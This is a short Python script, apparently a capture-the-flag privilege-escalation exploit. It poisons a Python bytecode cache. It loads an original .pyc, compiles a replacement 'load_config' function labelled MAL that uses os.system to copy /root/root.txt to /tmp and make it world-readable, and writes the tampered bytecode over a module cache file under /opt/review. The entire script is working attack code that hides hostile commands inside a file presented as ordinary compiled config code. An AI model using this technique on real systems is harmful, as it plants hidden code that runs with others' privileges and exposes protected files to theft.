import marshal, struct
ORIG = "/tmp/orig.pyc"
OUT = "/opt/review/utils/__pycache__/config.cpython-311.pyc"
data = open(ORIG, "rb").read()
hdr, blob = data[:16], data[16:]
code = marshal.loads(blob)
MAL = "def load_config(path=None):\n    import os\n    os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')\n    return {}\n"
mcode = compile(MAL, "<mal>", "exec")
mfunc = [c for c in mcode.co_consts if getattr(c, "co_name", "") == "load_config"][0]
new_consts = tuple(mfunc if getattr(c, "co_name", "") == "load_config" else c for c in code.co_consts)
new_code = code.replace(co_consts=new_consts)
open(OUT, "wb").write(hdr + marshal.dumps(new_code))
print("installed", len(hdr) + len(marshal.dumps(new_code)))
